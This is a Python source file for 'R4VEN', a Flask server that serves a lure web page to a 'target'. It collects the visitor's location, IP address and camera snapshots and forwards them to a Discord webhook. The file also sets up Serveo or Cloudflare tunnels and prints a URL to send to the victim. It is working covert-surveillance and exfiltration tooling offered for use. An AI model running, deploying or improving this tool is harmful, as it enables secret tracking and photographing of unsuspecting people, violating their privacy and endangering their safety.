import sys
import requests
import os
import socket
import subprocess
import threading
import logging
import argparse
import re
import time
import mimetypes
from pathlib import Path
from werkzeug.utils import secure_filename
from security import (
    validate_webhook_payload, validate_file_content, sanitize_filename,
    secure_file_path, get_client_ip, is_rate_limited, log_security_event,
    SecurityError
)
from flaredantic import FlareTunnel, FlareConfig
from flask import Flask, request, Response, send_from_directory
import signal
from utils import get_file_data, update_webhook, check_and_get_webhook_url

# Global flag to handle graceful shutdown
shutdown_flag = threading.Event()

HTML_FILE_NAME = "index.html"
DISCORD_WEBHOOK_FILE_NAME = "dwebhook.js"
MAX_FILE_SIZE = 10 * 1024 * 1024  # 10MB
ALLOWED_EXTENSIONS = {'jpg', 'jpeg', 'png', 'gif', 'webp'}
UPLOAD_FOLDER = 'snapshots'

if sys.stdout.isatty():
    R = '\033[31m'  # Red
    G = '\033[32m'  # Green
    C = '\033[36m'  # Cyan
    W = '\033[0m'   # Reset
    Y = '\033[33m'  # Yellow
    M = '\033[35m'  # Magenta
    B = '\033[34m'  # Blue
else:
    R = G = C = W = Y = M = B = ''

app = Flask(__name__)

parser = argparse.ArgumentParser(
    description="R4VEN - Track device location, and IP address, and capture a photo with device details.",
    usage=f"{sys.argv[0]} [-t target] [-p port]"
)
parser.add_argument("-t", "--target", nargs="?", help="the target url to send the captured images to", default="http://localhost:8000/image")
parser.add_argument("-p", "--port", nargs="?", help="port to listen on", type=int, default=8000)
args = parser.parse_args()

def should_exclude_line(line):
    # Add patterns of lines you want to exclude
    exclude_patterns = [
        "HTTP request"
    ]
    return any(pattern in line for pattern in exclude_patterns)

@app.route("/", methods=["GET"])
def get_website():
    html_data = ""
    try:
        html_data = get_file_data(HTML_FILE_NAME)
    except FileNotFoundError:
        pass
    return Response(html_data, content_type="text/html")

@app.route("/dwebhook.js", methods=["GET"])
def get_webhook_js():
    return send_from_directory(directory=os.getcwd(), path=DISCORD_WEBHOOK_FILE_NAME)

@app.route("/location_update", methods=["POST"])
def update_location():
    client_ip = get_client_ip(request)
    if is_rate_limited(client_ip):
        return Response("Rate limit exceeded", status=429)

    data = request.json
    if not validate_webhook_payload(data):
        log_security_event("INVALID_PAYLOAD", "Invalid webhook payload received for location_update", client_ip)
        return Response("Invalid payload", status=400)

    discord_webhook = check_and_get_webhook_url(os.getcwd())
    update_webhook(discord_webhook, data)
    return "OK"

def allowed_file(filename):
    """Check if the uploaded file has an allowed extension."""
    return '.' in filename and \
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

def validate_file_size(file_obj):
    """Validate file size."""
    file_obj.seek(0, os.SEEK_END)
    file_size = file_obj.tell()
    file_obj.seek(0)
    return file_size <= MAX_FILE_SIZE

@app.route('/image', methods=['POST'])
def image():
    try:
        client_ip = get_client_ip(request)
        if is_rate_limited(client_ip):
            return Response("Rate limit exceeded", status=429)

        if 'image' not in request.files:
            return Response("No image file provided", status=400)
        
        file = request.files['image']
        
        if file.filename == '':
            return Response("No file selected", status=400)
        
        # Validate file type
        if not allowed_file(file.filename):
            return Response("File type not allowed", status=400)

        # Validate file content beyond extension
        if not validate_file_content(file):
            log_security_event("INVALID_FILE_CONTENT", f"Invalid file content detected for {file.filename}", client_ip)
            return Response("Invalid file content", status=400)
        
        # Validate file size
        if not validate_file_size(file):
            return Response("File too large", status=400)
        
        # Create secure filename
        filename = sanitize_filename(file.filename)
        timestamp = time.strftime("%Y%m%d-%H%M%S")
        if '.' in filename:
            file_extension = filename.rsplit('.', 1)[1].lower()
            secure_name = f"{timestamp}.{file_extension}"
        else:
            secure_name = f"{timestamp}"
        
        # Ensure upload directory exists
        upload_path = Path(UPLOAD_FOLDER)
        upload_path.mkdir(exist_ok=True)
        
        # Save file securely
        try:
            file_path = secure_file_path(str(upload_path), secure_name)
        except SecurityError as e:
            log_security_event("PATH_TRAVERSAL", str(e), client_ip)
            return Response("Invalid file path", status=400)

        file.save(str(file_path))
        
        # Send to Discord webhook
        webhook_url = check_and_get_webhook_url(os.getcwd())
        with open(file_path, 'rb') as img_file:
            files = {'image': img_file}
            response = requests.post(webhook_url, files=files, timeout=30)
        
        logging.info(f"Image saved: {secure_name}")
        return Response(f"{secure_name} saved and sent to Discord webhook")
        
    except Exception as e:
        logging.error(f"Error processing image: {str(e)}")
        return Response("Internal server error", status=500)

@app.route('/get_target', methods=['GET'])
def get_url():
    return args.target

#run_flask function to handle threading
def run_flask(folder_name):
    try:
        os.chdir(folder_name)
    except FileNotFoundError:
        print(f"{R}Error: Folder '{folder_name}' does not exist.{W}")
        sys.exit(1)

    # Start Flask in a separate thread
    flask_thread = threading.Thread(target=app.run, kwargs={"host": "0.0.0.0", "port": args.port, "debug": False})
    flask_thread.daemon = True
    flask_thread.start()

    # Keep the main thread running to monitor the shutdown flag
    try:
        while not shutdown_flag.is_set():
            time.sleep(0.5)
    except KeyboardInterrupt:
        print(f"{R}Flask server terminated.{W}")
        shutdown_flag.set()

def signal_handler(sig, frame):
    """Handles termination signals like CTRL+C."""
    print(f"{R}Exiting...{W}")
    shutdown_flag.set()  # Set the shutdown flag to terminate threads
    sys.exit(0)

# Attach signal handler for CTRL+C
signal.signal(signal.SIGINT, signal_handler)

# Cloudflare tunnel with non-blocking handling
def run_tunnel():
    try:
        config = FlareConfig(
            port=args.port,
            verbose=True  # Enable logging for debugging
        )
        with FlareTunnel(config) as tunnel:
            print(f"{G}[+] Flask app available at: {C}{tunnel.tunnel_url}{W}")
            
            # Keep the main thread running to monitor the shutdown flag
            while not shutdown_flag.is_set():
                time.sleep(0.5)
    except Exception as e:
        logging.error(f"Error in Cloudflare tunnel: {e}")
        print(f"{R}Error: {e}{W}")

# Serveo
def start_port_forwarding():
    try:
        command = ["ssh", "-R", f"80:localhost:{args.port}", "serveo.net"]
        logging.info("Starting port forwarding with command: %s", " ".join(command))
        
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        
        url_printed = False
        for line in process.stdout:
            line = line.strip()
            if line:
                if "Forwarding HTTP traffic from" in line and not url_printed:
                    url = line.split(' ')[-1]
                    formatted_url_message = (
                        f"\n{M}[+] {C}Send This URL To Target: {G}{url}{W}\n {R}Don't close this window!{W}")
                    print(formatted_url_message)
                    logging.info(formatted_url_message)
                    url_printed = True
                elif not should_exclude_line(line):
                    logging.info(line)
                    print(line)
        
        for line in process.stderr:
            line = line.strip()
            if line:
                if not should_exclude_line(line):
                    logging.error(line)
                    print(line)

    except Exception as e:
        print(f"An error occurred while using Serveo: {e}", "error")

# Function to check if Serveo is up
def is_serveo_up():
    print(f"\n{B}[?] {C}Checking if {Y}Serveo.net{W} is up for port forwarding...{W}", end="", flush=True)
    try:
        response = requests.get("https://serveo.net", timeout=3)
        if response.status_code == 200:
            print(f" {G}[UP]{W}")
            return True
    except requests.RequestException:
        pass
    print(f" {R}[DOWN]{W}")
    return False

# User choice
def ask_port_forwarding():
    serveo_status = "Site is Up" if is_serveo_up() else "Down! Currently not working"
    print(f'____________________________________________________________________________\n')
    print(f"{B}[~] {C}Choose port forwarding?{W}\n")
    print(f"{Y}1. {W}serveo ({R}{serveo_status}{W})")
    print(f"{Y}2. {W}cloudflare {G}(recommended)")
    print(f"{Y}3. {W}None, I will use another method")
    print(f"\n{M}Note:{R} If 1,2 does not work..{W}Use option {G}3{W} and port forward manually using tool like Ngrok\n")
    choice = input(f"\n{B}[+] {Y}Enter the number corresponding to your choice: {W}")
    return choice

#print(f"\n{B}[?] {C}Checking if {port} is available...{W}", end="", flush=True)

# Port check
def is_port_available(port):
    """
    Check if a port is available.
    """
    print(f"{B}[?] {C}Checking if port {Y}{port}{W} is available...{W}", end="", flush=True)
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        if sock.connect_ex(("127.0.0.1", port)) != 0:
            print(f" {G}[AVAILABLE]{W}")
            return True
        else:
            print(f" {R}[IN USE]{W}")
            return False
